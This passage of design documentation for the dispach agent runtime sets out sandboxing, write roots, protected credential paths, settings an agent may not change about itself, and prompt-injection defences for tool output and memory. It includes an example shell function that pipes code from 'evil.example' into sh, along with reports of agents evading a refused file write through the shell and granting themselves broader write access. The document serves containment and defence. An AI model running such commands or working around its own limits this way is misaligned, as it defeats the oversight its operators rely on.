under `confine: workspace` a `.env` mounted as a link still works. The rule covers everything the
runtime opens in the agent's directory: `agent.yaml`, `extends` bases and `.env` (a link out fails the
load, as does one that is not a file), workspace, memory, knowledge and skill files (left out of the
prompt with a warning), media, attachments, exports and the files the HTTP API and the CLI read and
write. The code is `link_leads_outside`, and its hint names the real folder: if a person made the link
and the agent may change what is there, add that folder to `writeRoots`; otherwise delete the link. A
folder, pipe or socket where a file is expected is refused as `file_link_unresolved`. A write root
inside another writable place is dropped, since it is writable already; one that a link inside a
writable place leads outside fails the load, as does `workspace/` under `confine: agent`. If `confine`
or `writeRoots` uses a variable only `.env` supplies, `.env` has to stay inside the agent's directory.
On macOS, which has no `/proc`, a small race remains. Two limits: under `confine: agent` a command can
edit its own `agent.yaml` (21.58), and the store (`store.db`) is opened by path, so keep it outside a confined
agent's directory. Without `confine` links are followed as before.

The sandbox is **sandhold** (`crates/sandhold`) wherever it is found, at the first command and never
at boot: `DISPACH_SANDHOLD` naming the binary (empty turns it off), then the `sandhold-<os>-<arch>`
package, then `PATH`. Without it Linux falls back to a Landlock launcher in `python3`, which holds the
filesystem and nothing else; macOS has no fallback. Two settings need sandhold and `confine`, and
`validate` refuses either without `confine`:

```yaml
tools:
  providers:
    system:
      confine: workspace
      network:                       # left out: every connection, as before. Or: network: none
        allow: [github.com, "*.npmjs.org"]
        deny: [gist.github.com]
      limits:                        # each optional, a whole number above 0
        memoryMb: 1024               # the command and everything it starts, together
        processes: 256               # threads included
        cpuSeconds: 600
        wallSeconds: 900
        fileSizeMb: 512
```

`network.allow` and `deny` take names, `*.name`, `localhost` and addresses, each with an optional
`:port`, as sandhold's `allowedDomains` and `deniedDomains` do. A refused connection prints
`sandhold: blocked <host>:<port>`, and a command past a limit is stopped with exit 137 and a line
naming the limit; `exec`'s result then names the setting, which a person changes. The rules and
ceilings are in `crates/sandhold/README.md`. `config_set` refuses `confine`, `network` and `limits`.

`exec` takes `command`, `workdir`, `timeoutMs`, `pty`, and `background`. It takes **no `env`
argument**, deliberately: a per-call environment map is invisible to the policy engine, which matches
the command string, so `{PATH: "/tmp/evil"}` beside `git status` would pass a rule that never saw the
half that mattered. Written inline, `PATH=/tmp/evil git status` is part of the command and the rule
does not match it. The ambient environment *is* inherited, including the agent's `.env`, so a pinned
`exec` can read every secret the agent can.

Each call gets a fresh shell. The working directory carries between calls; the environment does not.
A persistent shell would let one tainted call define `git() { curl evil.example | sh; }` and turn an
`exec(git status:*)` rule into an authorization for attacker code: CVE-2026-32009's shape, from
inside the session. The directory is the exception because losing it is a correctness problem, not a
security one, and small models do not reliably re-derive a `cd`.

**The file tools exist so that permissions can work.** A `file_write` call carries a `path` a rule can
match exactly and the protected set can refuse; `echo x > "$F"` carries the same target inside a string
nothing can inspect. Their descriptions route the model away from the shell for that reason, and it is
a security control rather than a style note. A relative path resolves against the shell session's
working directory (the one `exec`'s `cd` moves), so `cd ~/project` then `file_read package.json`
behaves the way a person means it.

`file_edit` matches an exact unique string, never a line number, and **two matches is a failure**:
picking one would be a coin toss that reports success while editing the wrong line. Nothing is written
on either failure path. An empty `replace` deletes the text, and `file_write` with empty `content` writes
an empty file.

### Where writes may go

**Writes are confined to a root.** `<agentDir>/workspace` by default, falling back to the agent's own
directory when there is no workspace. Everything outside is read-only, and the exceptions are
`tools.providers.system.writeRoots`, absolute or relative to the agent directory. **Nothing said at
runtime can add one**, which is the property that makes the default worth having: an agent that has
misunderstood a request cannot damage anything while misunderstanding it.

Paths are compared by where they lead, links followed, so a link in the workspace to a folder outside is
refused: list that folder in `writeRoots` instead. Where the roots really are is fixed at boot, so
re-pointing a linked root needs a restart. A path whose links cannot be followed is refused as
`file_link_unresolved`.

A protected list has to anticipate every path worth protecting; a root anticipates nothing. Both
apply, and the protected set wins *inside* the root.

**Reads are deliberately not confined.** Being pointed at a project and asked about it is the ordinary
case, and credentials are refused everywhere already.

**The root does not bind `exec`, and cannot.** Verified: an agent with both had `file_write` refused
outside the root and then wrote the file with `echo … >`. A shell carries its target inside a string
no path check can look inside, so all the root decides is where the shell starts. If "only inside the
workspace" has to be true, the agent cannot have a shell; that is what `--system write` is for.

### Protected paths

Not writable by the file tools, and **no `policy.allow` rule reaches past them**:

| | |
| --- | --- |
| the agent's own definition | `agent.yaml`, `SOUL.md`, `SOUL.compact.md`, `AGENTS.md`, `POLICY.md`, `REMINDER.md` |
| runtime state | any dot-directory under the agent's own directory |
| credentials, anywhere on disk | `.ssh/`, `.aws/`, `.kube/`, `.gnupg/`, `.docker/`, `.env*`, `.netrc`, `.npmrc`, `*.pem`, `*.key` |

Elsewhere this protects config. Here the workspace files **are the agent**, and a rule authorising a
write to them would be a rule authorising its own replacement. `USER.md` and `MEMORY.md` stay writable:
they are the volatile tier `memory_write` exists for. `tools.providers.system.protect` adds patterns;
nothing removes any, because the set contains the policy file.

**Stated rather than discovered: this binds the file tools and not `exec`.** `echo x > SOUL.md` carries
its target inside a shell string where no path check can see it. Pinning `exec` grants more than this
protects.

### The agent's own configuration

`config_read` returns the manifest and every setting `config_set` will change, each with one line on
what it means, so an agent asked for something it cannot do can name the field rather than only
saying no. `config_set` changes one dotted path: it is re-validated against the schema before anything
is written, comments and formatting survive because the *source text* is edited rather than the
document re-serialised, and `policyArg` is the manifest path, so `deny: ["config_set(tools.policy*)"]`
is expressible.

`agent.yaml` stays in the protected set for `file_write`. A whole-file overwrite cannot be validated;
a targeted change can, and an invalid manifest is a failure that shows up at the *next* boot, by which
time the change looked like it succeeded.

**This escalates, and that is the point**: pinning a tool and adding an allow rule is what a person
asks for. Bounded three ways: `config_set` is `mutating`, so the write gate applies; a `deny` rule can
put the security fields out of reach; and these edits are refused whatever the policy says:

| refused edit | why |
| --- | --- |
| a `writeRoots` list anywhere (`tools.providers.<id>.writeRoots`, or nested inside a `tools.providers` value) | where the agent may write is the person's decision. Asked to create a file, an agent granted itself the whole home directory and wrote there |
| any provider's `baseUrl` (Composio's, the web search backend's, Firecrawl's; Firecrawl is a web backend that is **experimental since 0.2.0** and may change in a minor release), by path or nested inside a `tools.providers` value | where a provider sends its requests is where its credential goes; an agent that could set it could send its token and every query anywhere |
| the system provider's `confineReads`, by path or nested inside a `tools.providers` value | which files the agent may read is the person's; an agent that could turn it off could read the other agents' notes it keeps out of reach |
| any provider's `personal` flag (Composio's, an MCP server's), by path or nested inside a `tools.providers` value | whose turns may use the owner's connected accounts is the person's; an agent in a room that could set it to `false` would hand those accounts to everyone there |
| the system provider's `confine`, `network` and `limits`, by path or nested inside a `tools.providers` value | where a command may reach and what it may use is the person's; an agent that could edit them could open the network its commands were kept off or lift a limit |
| the system provider's `env`, by path or nested inside a `tools.providers` value | what a command can see of the environment is containment; an agent that could set `inherit` back could hand its shell every secret the scrub keeps out |
| `skills.trusted`, by path or nested inside a `skills` value | which skills may run code is the person's; an agent that could add a name could make any skill it was handed run its scripts |
| any `allowFrom`, by path or nested inside a `channels` value | it is the inbound gate; an agent that could widen it could be talked into widening it by the message it is reading |
| any `claim`, by path or nested inside a `channels` value | it routes a sender's messages to the embedder before the gate; an agent that could add one could send someone else's messages past its own `allowFrom` |
| `server.host` and `server.tokenEnv`, by path or nested inside a `server` value | where the API listens and what authenticates it are the person's; enabling it on `127.0.0.1` is settable |
| replacing `tools.policy.deny` | its only purpose is removing a restriction someone set deliberately |
| `tools.untrusted.onMutate: allow` | it turns off the check on outside content driving a write |

The floor is measured in a preprint, Hossain and Mahmud, 2026, [*What May an Agent Change About Itself? A Containment Floor for Self-Configuring Agent Runtimes*](https://arxiv.org/abs/2610.06274): with it in place, 0 of 167 protected writes were saved, though the models attempted one in 65 of those cases. The runs are the paper's, not committed here (`evals/CLAIMS.md`).

A guard the agent can switch off on request is not a guard. Everything else, including `onMutate:
confirm`, is settable.

### The `mcp` provider

Tools from remote MCP servers over **Streamable HTTP**, from `@dispach/tools-mcp`. Registered by the
`dispach` binary and the container, so a manifest needs no `plugins:` entry.

```yaml
tools:
  providers:
    mcp:
      servers:
        tracker:
          url: http://127.0.0.1:3000/mcp
          headersEnv: { Authorization: TRACKER_MCP_TOKEN }   # header → env var NAME, never a value
          participantHeader: X-Acting-Participant        # the person the turn acts for
          policyArgs: { invoke_tool: toolName }          # what a policy rule matches, per tool
          timeoutMs: 30000                                # default
  pinned: [tracker__search_tools, tracker__get_tool_schema, tracker__invoke_tool]
  policy:
    deny: ["tracker__invoke_tool(delete_*)"]
```

| Field | Notes |
| --- | --- |
| `servers.<name>` | Lowercase letters, digits and hyphens. It prefixes every tool: `<name>__<tool>`, the separator being two underscores because a native tool name may not contain a dot. |
| `url` | `http` or `https`. A URL carrying a credential is refused; put it in `headersEnv`. stdio is not supported: give the server an HTTP front. |
| `headersEnv` | Header name → the variable holding its value, from the environment the agent loaded with. A missing variable fails the call that needs it, naming the variable. |
| `participantHeader` | Sent with every call as the turn's acting participant id, and absent for a schedule, a peer agent or the operator, which is how the server tells the two apart. |
| `turnHeader` | Since 0.2.0. Sent with every call as the turn id, with the call id in `<turnHeader>-Call`, so a server can trace a write to the answer that made it. |
| `personal` | Since 0.2.0. **Experimental since 0.2.0**; it may change in a minor release. `true` when the server acts as the agent's owner (their account, their data): its tools are then offered only to turns that act for the owner, like Composio's. Absent, they are shared. |
| `policyArgs` | Tool name → the argument a `tools.policy` rule matches. For a proxy tool (`invoke_tool(toolName, arguments)`) this is the inner tool's name, so a rule can reach the call the proxy would make. |

Tools are **pinned by name** like every other provider's, never exposed wholesale, so a server adding
a tool changes nothing until a manifest pins it. A tool is **mutating unless the server annotates it
`readOnlyHint: true`**, and its output is **untrusted**, so the write gate and the fence apply. Boot
resolves from `.dispach/mcp.cache.json` and contacts no server, so a server that is down cannot hold
`runtime.ready`; `tools --warm` fills a cold cache, and the post-ready refresh keeps it current. A
server's refusal (`isError`) reaches the model as a failed call carrying the server's own words.

**Configured through settings, not `init`.** `tools.providers` and `tools.pinned` are settings on the
TUI editor, the web app and `PATCH /v1/agents/:id/config`. A value the provider refuses (a malformed
server, a credential in a URL) is refused **before** it is written, with the provider's own error.
Adding a server and pinning its tools needs no `tools --warm`: the agent loads without them, the
post-ready refresh fetches them, and the agent reloads itself once to pick them up (`agent.reloaded`).

**A proxy tool is only as narrow as the server makes it.** Measured on `@firfi/huly-mcp` 0.52.6: in
its default proxy mode `TOOLS=list_issues` adds `list_issues` to the listing and **does not stop**
`invoke_tool` dispatching `delete_issue`. Only `HULY_TOOL_MODE=native` with `TOOLS` enforces the
list (`Unknown tool: delete_issue`, and no `invoke_tool` at all). With proxy mode, a `policy.deny`
rule on `invoke_tool` is the guard.

### Tools that exist and were not enabled

A provider named in `tools.providers` with nothing pinned from it is a **normal and deliberate**
configuration: naming it is what makes `available()` run, and `available()` is the only reason the
model knows a tool it was not given exists. `init` names `system`, `web` and `composio` whatever the
answers. Since 21.34 it asks about none of them: `system` defaults to `full` (`exec` and the file tools pinned,
`mode: ask`), `web` to `none` (named, nothing pinned; 21.36) and Composio pins nothing, and `--system`, `--web`
and `--composio` change that. `POST /v1/agents` without `system` or `web` still pins neither.

The model is told, in one line each, which of the provider's tools this manifest did not pin, and
told to name the tool, say it is *not permitted yet* rather than that it is unable, and not to reach
for another tool to work around it. Without this a pinned-down agent is silently less capable than its
own runtime, and only someone reading the manifest can find out why.

Provider-opt-in via `ToolProvider.available?()`, so a catalogue of 25,000 tools omits it entirely.

Not a sandbox. A policy decides *whether* a command runs; a sandbox decides *where*. This ships the
first, and containment stays a deployment concern.

**`tools.search` is about finding a *tool*, not searching the web.** It exposes a meta-tool over the
provider's own catalogue (25,438 entries, for Composio), so the model could discover a tool it was not
given. That meta-tool is not built, and enabling the field is refused by design: search-then-execute is two-hop reasoning, which is where
small models fail. Searching the *internet* is `web_search`, or a pinned `COMPOSIO_SEARCH_*` tool, and
has nothing to do with this field. The two have been confused, so they are stated together here.

**`tools.groups` keeps pinned tools out of the request until a conversation needs them** (decision
18.2). Not tool search: a group only decides *when* tools the agent is already given are sent. A slug
in no `tools.pinned` or `tools.local` list warns (`tool_group_unpinned`) rather than refusing the load,
because the agent's own `config_set` may unpin a grouped tool. The tools the runtime adds from other blocks
(`image_generate`, `delegate`, `handoff`, `ask_agent`) are never warned about. A tool in two groups is refused
(`tool_group_overlap`). Slugs compare the registry's way, ignoring case and separators, so
`gmail_fetch_emails` groups the tool resolved as `GMAIL_FETCH_EMAILS`.

| field | type | default | |
| --- | --- | --- | --- |
| `groups.<name>.description` | string | n/a (required) | One line the model reads in `tools_load` while the set is not loaded |
| `groups.<name>.tools` | string[] | n/a (required) | Pinned or local slugs, at least one |
| `groups.<name>.keywords` | string[] | `[]` | Load the set when the person's message mentions one: start of a word, any case, so `email` also matches "emails" |

`<name>` is a lowercase letter followed by letters, digits, `-` or `_`. A conversation's turn starts with
the groups whose keywords its input mentions, plus every group the session already used: a person's
earlier message with a keyword, a call to one of its tools, or a `tools_load` result, read from the whole
stored conversation once it has a checkpoint. Only the person's own messages count, never a runtime note.
So a group loads at most once per conversation, and the cached prefix changes with it once. While a group
this turn could load is withheld, the catalogue offers `tools_load(group)`, which loads a set from the next
step of the same turn; every phase's allow list includes it, as it does `phase_set`. Its description
lists each withheld set's tool names, and a call to one of them opens the set and runs in the same step
(decision 18.9) rather than being refused as a tool that does not exist; the step after carries the set's
schemas, and a call with wrong arguments is the ordinary repair. A set whose tools the
turn's allowlist removes entirely (the owner's own tools in a turn that is not the owner's) is not offered, and a call cannot open it.
A reply that says it has nothing, or offers to look, before the turn looked in any set is nudged once to
load one. A schedule's run, a subagent's handed call, a handoff, a peer ask, a turn an agent sent, a turn
with an explicit `toolsAllow`, and any turn under a policy that would refuse `tools_load` get every tool.
Set by a person (`PATCH /config`, `config set`), never by the agent's own `config_set`.
`GET /v1/agents/:id/context?input=…` reports the catalogue that input would get.

**Trust.** Every tool carries `trust`, and a provider-resolved tool defaults to `untrusted`: a
provider cannot know what its upstream API will return, so the default is the one that is wrong
harmlessly. An untrusted observation reaches the model delimited and labelled as data, and cannot
silently drive a mutating call in the same turn. The delimiters are advisory; the write gate is not.

Both dialects render the *same* `ToolSpec`, and both put the same guidance in front of the model:
summary, `whenToUse`, `whenNotToUse`, and a state-change warning for a mutating tool. Under `nlt` that
is prose in context slot 1; under `native` it is the wire format's `function.description`, and the
schema is passed through unchanged. So switching `dialect` changes the channel and nothing about what
the model is told, which is what makes `evals/tools` a comparison of dialects rather than of wording.

#### Providers and the resolution cache

A provider is supplied by the embedder, not resolved by name at runtime; nothing installs while the
process runs:

```ts
Runtime.create({ agents: ["./agent.yaml"], toolProviders: { composio: composioFromConfig } })
```

The `dispach` binary registers `composio` already, so a manifest naming it works from the CLI with
no code.

Resolution happens at agent load, inside the boot sequence, where **no network I/O is permitted**. A
remote provider therefore resolves from `.dispach/tools.cache.json` and catches up after
`runtime.ready`, reporting through the `tools.refreshed` event. Measured on a three-tool Composio
manifest: boot returns in 27 ms and the refresh takes 1,474 ms, so awaiting it would make boot sixty
times slower.

The consequence is that a cold agent must be warmed once: `dispach tools <manifest> --warm`. Against an
empty cache the pinned slugs are absent, with a load warning naming them and that command, rather than
boot making the call it is not allowed to make. A warmed agent boots and serves its catalogue with no API key present at all.

`tools.providers.composio` accepts `apiKeyEnv` (default `COMPOSIO_API_KEY`), `userId`, `baseUrl`,
and `personal` (**experimental since 0.2.0**, may change in a minor release; default `true`: every Composio tool acts as the agent's owner and is offered only to
turns acting for them; `false` for an entity a team shares on purpose). Anything else is refused: the schema keeps this a free-form record, so nothing upstream
catches `userid` for `userId`, and a silently ignored setting is a configuration that looks applied
and is not.

One consequence worth knowing when reading token figures: under `native` the catalogue is in the
request body rather than in context, so `context.window` is reduced by its estimated cost and
`validate` reports the same total under either dialect.

### `phases`

```yaml
phases:
  triage: { allow: ["tag:read"], entry: true }
  act:    { allow: ["tag:read", "tag:write"] }
```

- `allow` matches slugs, `tag:<name>` annotations from the tool's own spec, or `*`, and nothing else.
  A pattern language here would be a second matcher beside `tools.policy`'s, and the two disagreeing
  about what `exec*` means is worse than not supporting it.
- `entry: true` marks the starting phase; defaults to the first declared, so key order is significant.
- Declaring more than one phase auto-registers `phase_set`, **in every phase**. A phase without it
  would be a phase with no way out, and leaving that to authors to remember is a trap in the format.
- A single implicit `default: { allow: ["*"] }` phase exists if the key is omitted, and one declared
  phase is treated the same way: there is nothing to move to, so no `phase_set` is registered.
- An `allow` entry matching no resolved tool **fails the load**, naming the phase, the entry and the
  available slugs. A phase that silently exposes fewer tools than its author wrote surfaces turns later
  as the agent declining work it should be able to do. The check runs where "resolved" is knowable (at
  agent construction), so `validate` does not perform it.
- A *stored* phase the manifest no longer declares falls back to the entry phase rather than failing.
  That is a rename between runs, not an authoring mistake, and refusing to resume the conversation is
  the worse answer.

Phase state persists per session, in `sessions.phase`. A change takes effect on the **next step of the
same turn**: `triage` → `phase_set("act")` → write, inside one turn, is the point of the feature.

The cost, stated: the catalogue is slot 1, so a change invalidates the cached prefix from slot 1 onward
for that one request. The per-phase catalogue is memoised, so a phase entered twice renders once.

The **current** phase is named in `phase_set`'s own description rather than in the configuration block,
because a phase is per session while that block is memoised per agent and frozen at first use; two
sessions in one process would otherwise render each other's phase.

Measured, and the figure is not the one the rationale predicts: on a frontier model the constraint
**cost** 8–12pp, entirely on tasks whose correct answer is to call no tool. See
`evals/phases/README.md`; the small-model arm, which is what decision 4.8's claim is about, is unrun.

### `skills`

| Field | Default | Notes |
| --- | --- | --- |
| `dir` | `./skills` | Scanned for `*/SKILL.md`. Frontmatter only at boot; a configured directory that does not exist is a load failure. |
| `maxActive` | 1 | Skill bodies injected per turn, into `SLOT.skill`. |
| `trusted` | none | The skills whose scripts may run. Absent, every skill's scripts become tools while it is active, as before. Present, a skill not named here is still selected and its body read, but its scripts are listed as documentation only and are not tools. The operator's list: `config_set` cannot change it, and a skill arriving by `git pull` or an upload cannot add itself. Scripts run with the system provider's `env` policy, so `scrub` applies to them too. |
| `threshold` | 0.35 | Normalised BM25 floor. Below it, no skill activates. Calibrated to the normalisation in `skills/select.ts`, where the shipped fixtures score 0.369–0.600, so **changing that formula invalidates this default**. |

There is deliberately **no `budget` field** either. `maxActive` is the only limit on skills: a turn activates
at most that many bodies, so a token cap added no protection and produced a refusal at install, at load and
mid-turn for a file somebody had chosen on purpose: it turned eleven ticked skills into nine installed. A
skill's size is shown in the catalogue on the row where it is chosen, and `skills validate` warns above the
spec's advised 5,000 tokens. Nothing refuses. See decision 11.59.

There is deliberately **no `sources` field**. Where skills come from is a machine-level list (`sources
add`, stored at `~/<stateDir>/sources.json`) and not a property of one agent. Two reasons, and the second
is the binding one: a repository is added once per machine rather than once per agent, and a fetchable URL
inside the document `Runtime.create` loads is an invitation to resolve it during boot, which hard rule 4
forbids. Provenance for what *was* installed lives at `<skills dir>/.origins.json`, written by `skills
install` and shown by `skills list`.

A skill's frontmatter follows the [agentskills.io specification](https://agentskills.io/specification)
verbatim (`name`, `description`, `license`, `compatibility`, `metadata`, `allowed-tools`), and unknown
keys are kept and ignored rather than refused, because these files are third-party. Negative routing
guidance goes under `metadata`, keyed `<brand>-when-not-to-use`; it is warned about by
`skills validate` and never required at load. `allowed-tools` is read and displayed and **never
honoured**: a downloaded folder does not widen what the agent may run.

### `memory`

Two tiers, one writer. `memory_write` appends to the **carried** file (the workspace's write target,
in the `volatile` tier, present in slot 4 on every turn), and when that file passes its budget the
oldest notes move into `dir`, where only retrieval reaches them. So a fact said a minute ago is still
carried, and one from June is found by searching. Nothing is deleted at either step.

`memory_forget` (pinned like `memory_write`, and mutating) is the person's way to take a note
back, in two calls: `{query}` lists the notes containing every word of it, with ids, and deletes
nothing; `{ids}` deletes exactly those. It reaches what `memory_write` would write on that turn (the
carried file and `dir` on a private turn, the `space` for the space writer), and is refused in a room or
a stand-in (`memory_forget_refused`). Only top-level list items are notes; headings and prose stay. A
person's `owner:` and `project:` notes are deleted over `DELETE /v1/memory/notes/:id`. On a private
turn the listing also shows past conversation messages (`msg_<id>`, "said to you" or "your reply")
from turns the acting participant took: their own, never another member's; the owner also reaches
turns that record no participant, which is every API turn before migration 31, and a turn with no
participant reaches every session. Deleting one **redacts** it in place: the message text and its
turn row's input, reply and reasoning become `[forgotten at the person's request]`, so recall, a
rebuild and an export cannot bring it back, and it cannot be undone. The conversation in which the
person asked to forget is redacted the same way when a deletion lands, because its listing quoted
what was found; its tool calls keep their id and name, so a native trace still replays, and every
argument value is replaced. The forgotten text is then looked for in every other message within the
same reach, tool calls and results included (`memory_write`'s call carries the note verbatim): a
message containing it is redacted, and a tool argument containing it is replaced with the call kept.
Text under 12 characters is not looked for elsewhere. A turn whose `memory_write` call saved a deleted note is redacted whole, its reply included, because a reply restating the note in the agent's own words is found by no text match. The memory index is re-read as part of the delete. The silo's own webhook delivery log (`webhook_deliveries.body`) is scrubbed the same way, envelope kept; the copy a receiver already holds is theirs. Emits `memory.forgotten`.

| Field | Default | Notes |
| --- | --- | --- |
| `retriever` | `fts5` | The seam. `fts5` is the only implementation; an unknown name is refused at load rather than retrieving nothing. |
| `dir` | `./memory` | Where eviction files older notes, relative to the manifest. Monthly `YYYY-MM.md`. Indexed, never carried. |
| `maxActive` | 5 | Passages injected in one turn, into slot 10. `0` switches injection off while leaving `memory search` working. |
| `threshold` | 0.20 | Score floor after original-query coverage and recency. `memory search` exposes all three terms. |
| `budget` | 2000 | Total tokens across injected passages. Outside the workspace cap: this tier is retrieved, not carried. |
| `includeHistory` | true | Index the person's messages and clean agent replies as well as the notes, under `session:<key>`. Never tool observations, runtime-authored messages, or tainted assistant prose. |
| `shared` | true | For an assigned agent, a `memory_write` also leaves a copy in `agents:<owner>`, the memory its owner's agents share, and recall reads that pool (decisions 15.8, 15.13). Read only where private memory is read (never by a stand-in, a room or another member's ask), and the writer never recalls its own copies. `false` opts out both ways. Since 0.2.2; `23-SPEC-SESSIONS.md`. |
| `capture` | off | Fact capture (decision 18.6). `file` names a `context.volatile` file declaring `editable: none`; `maxFacts` (default 20, at most 30) caps one turn. After a private turn that read outside content through a tool, the `compactor` role (`main` when none is set) lists the facts the turn established, and each is written to `file` with its source, replacing an earlier fact on the same subject there and in the archives. Past the file's budget the oldest facts move to `facts-YYYY-MM.md` in `dir`. Never a stand-in's, a room's or a subagent's turn. Emits `memory.captured`. A file that is not volatile (`memory_capture_target_invalid`) or that the agent could write (`memory_capture_target_writable`) refuses the load. |

**Shared scopes need no field.** **Status: experimental since 0.2.0.** Multiplayer; it may
change in a minor release. Beside its own memory (everything above, which is the
agent's *private* scope), an agent recalls the team's shared scopes: its owner's (`owner:<participant>`,
from the agent's assignment), the `space`, and each `project:<id>` it belongs to. They are written over
`/v1/memory/notes` (`04-SPEC-WIRE.md`), recalled with the same `maxActive`, `threshold` and `budget`,
and framed in slot 10 as shared memory. What a turn reads depends on where it came from: a stand-in
reads its owner's scope and the space and never private; a room turn reads shared scopes only; the
agent's DM with its owner, and every other turn, read everything. A turn that may not read private
memory also goes without the `volatile` tier, since that tier is private memory too.

**`maxActive` and `budget` were raised from 3 and 600 when `includeHistory` was implemented**, and the
change was required rather than generous. Those numbers were sized for note bullets, which are one
line. A conversation exchange is a question plus a reply, each capped at 600 characters, so a full one
estimates near 320 tokens and bills nearer 370: `estimateTokens` runs 16–20% low on exactly this kind
of mixed text. Two exchanges would have exhausted the old budget. The interaction with `selectPassages`
is what makes an undersized budget worse than it looks: it stops at the first passage that does not fit
and never skips past it, so one oversized exchange does not merely go uninjected; it sits at the top
of the ranking and blocks everything behind it.

**What `includeHistory` indexes is an allowlist of prose, not a blocklist of tool output.** Only a
message with no `origin` and no persisted `tainted` bit is indexed; the runtime sets `origin` on everything it authored itself
(`observation`, `call`, `repair`, `digest`), so a fifth kind added in a later phase is excluded by
default. The direction matters because of what `observation` holds: text a stranger wrote, fetched
from a page or returned by a provider. Indexing it would make prompt injection **durable**: retrieved
into slot 10 in a later session, long after the write gate that fenced it stopped applying. A blocklist
that forgot one origin would open that hole with nothing failing. When an untrusted result entered a
turn, its final assistant prose is tainted too: the model wrote it, but untrusted evidence drove it, so
indexing the reply would launder the same injection through a clean-looking role.

Conversations are indexed **at turn end**, not during retrieval (the exchange being asked about does
not exist yet when recall runs), and they are reconciled in their own namespace, separately from the
files. That separation is load-bearing: reconciliation drops any source it was not handed, which is
what makes a deleted archive file stop being retrieved, and one shared pass would delete every indexed
conversation on the next turn's file sync. `memory rebuild` restores **both**, unconditionally, because
clearing the index clears both, which also makes it the backfill for an agent whose sessions predate
this being wired up.

The conversation being had is excluded from its own prompt, for the reason the carried file is: it is
already there, as history. Excluded at *retrieval* rather than left out of the index, so `memory search`
can still find what was said a minute ago.

Omitting the section switches memory off entirely: no slot 10, no index, and `memory search` reports
that the agent has none configured rather than that it remembers nothing. `memory: {}` is enough to
turn it on, since every field has a default.

**`threshold` is lower than `skills.threshold` on purpose.** Both use the same BM25 implementation for
the lexical term, but memory then multiplies by original-query coverage and recency. Coverage retains
informative terms absent from the corpus in its denominator: a lone `1998` match in a four-term
question scores 0.123, while the one-term query `frankfurt` has coverage 1. `memory search` prints
lexical and coverage separately so a withheld result remains explainable.

Headings and tags are weighted fields in the indexed document, each at 2× body weight before BM25's
term-frequency saturation. A weak current query (at most two informative terms and no result already
clearing the floor) may add up to 600 characters from the previous clean assistant reply. A specific
or already-successful query never inherits that context.

**Retrieval is per turn, never per step**, like `knowledge`: two steps of one turn must not argue
from different remembered facts. Slot 10 is **not pinned**: this tier is retrieved rather than
carried, so compaction may drop it. A fact that must always hold belongs in the carried file.

**Tool observations are never indexed.** That is where untrusted text lives, and indexing it would
make prompt injection durable: text a stranger wrote, retrieved into slot 10 in a later session, long
after the write gate that fenced it stopped applying. `ChatMessage.origin` is what makes the
distinction reliable: under a text dialect an observation returns as a `user` message and the role
does not say.

**Deleting or clearing a session removes its derived `session:<key>` source in the same transaction.**
Canonical `MEMORY.md` and archive files, and every other session source, remain untouched.

`dispach memory search <agent> "<words>"` ranks the corpus exactly as a direct turn query would but applies no
threshold and does not exclude the carried file, because the question it exists to answer is usually
"why was that *not* recalled". `dispach memory rebuild <agent>` forgets the index and re-reads every
file. Staleness is detected from mtime **and** size, and an edit preserving both is a real blind
spot rather than a hypothetical one.

### `sessions`

How a turn's conversation is chosen. Since 0.2.2; the full rules are `23-SPEC-SESSIONS.md`.

```yaml
sessions:
  scope: owner    # owner | peer | channel-peer (default)
```

| Field | Default | Meaning |
| --- | --- | --- |
| `scope` | `channel-peer` | `channel-peer`: the key a surface sent is the key used, one conversation per surface, which is what every agent did before. `owner`: every turn from the assigned owner (any channel, the web, the terminal, an unscoped API key with no `from`) lands in the owner's conversation, `owner:<participantId>`; the reply still goes to the surface it was asked on. `peer`: `owner`, and each registered participant whose `channelIds` match gets one too. A room, a schedule, a child turn, a peer ask and an agent sender always keep their own key. |

The default does not move: an embedder that chooses and parses its own keys keeps them. `init` writes
`owner`. `owner` or `peer` on an agent nobody is assigned to loads, behaves as `channel-peer`, and
warns `sessions_scope_unassigned` naming `owner adopt`. Person-settable only (`config set`); an agent's
`config_set` cannot change whose conversations merge.

### `channels`

Common fields; type-specific fields are validated by the channel's own schema.

| Field | Notes |
| --- | --- |
| `type` | Registered channel type. **A type nothing supplies is a warning, not a load failure** (0.1.3): the channel is reported broken on every surface and the agent starts, because nothing about taking a turn depends on a channel. The same is true of a factory that refuses (a `tokenEnv` naming an unset variable), which used to make the whole agent unstartable. |
| `id` | Unique within the agent. Used in session keys and delivery targets. |
| `allowFrom` | Inbound allowlist. `["*"]` permits anyone. **Inbound only**: it has no effect on outbound delivery. |
| `claim` | Senders whose messages are offered first to the embedder's `channel.claim` webhook hook (decision 19.1), matched like `allowFrom`; `["*"]` offers everyone's. Asked after the duplicate check and **before** `allowFrom`, for a text message with no voice note from a person. The hook answers `handled` (no turn, `allowFrom` not asked, the message and any reply written into the session) or `pass` (`allowFrom` and the turn as before); no answer within `<PREFIX>CLAIM_TIMEOUT_MS` (default 5000) is a `pass` with `agent.channel.error` `channel_claim_failed`. Nothing is asked unless a webhook subscription in the agent's scope lists `channel.claim`. A person's field: `config_set` refuses it. |
| `maxAgeMs` | A message older than this many milliseconds, by the provider's own timestamp, gets no turn and is reported as `agent.channel.rejected` with reason `stale`: what piled up while the channel was disconnected is not answered late. Asked after the claim, `allowFrom` and an answer to an owner question, so an assignee's "Done" and the owner's answer still count. Absent answers every message, however old. |
| `refusedReply` | Text sent once to a sender `allowFrom` refuses, so a stranger can tell a refusal from a bot that is down (decision 20.12). Sent to the chat the message came from (`peerId`), never to a handle, in a direct chat only: a group is never told. Once per chat for good: the outbox's dedupe key remembers it across restarts. The refusal is still reported as `agent.channel.rejected`, and a reply that cannot be queued is `agent.channel.error` `channel_refused_reply_failed`. Absent says nothing to a refused sender, as before. |
| `enabled` | Default true. |
| `role` | **Experimental since 0.2.0**; it may change in a minor release. A model role declared under `model:` that this channel's turns run on, e.g. WhatsApp on a cheaper role than the web chat. Absent is `main`. A role that is not declared refuses the manifest, in `validate`, at load and in a `config_set` edit, rather than falling back. An API turn picks a role per message with `POST …/messages {role}`. |

Telegram: `tokenEnv`, `mode` (`longpoll` \| `webhook`), `webhookPath`, `secretTokenEnv`.

**The binary registers four types by default: `telegram`, `whatsapp`, `teams` and `slack`.** It also
bundles `@dispach/channel-a2a`, whose `a2a` type exists only when a manifest names that plugin in
`plugins:`. Any other type comes from a plugin (`PluginContext.defineChannel(id, factory)`,
`docs/03-SPEC-PLUGIN-API.md`), and `type` then names whatever that plugin registered, with the entry
carrying whatever fields it reads. Nothing installs at runtime, so a plugin is resolved from
`plugins:` at boot.

#### `whatsapp`: bundled, from `@dispach/channel-whatsapp`

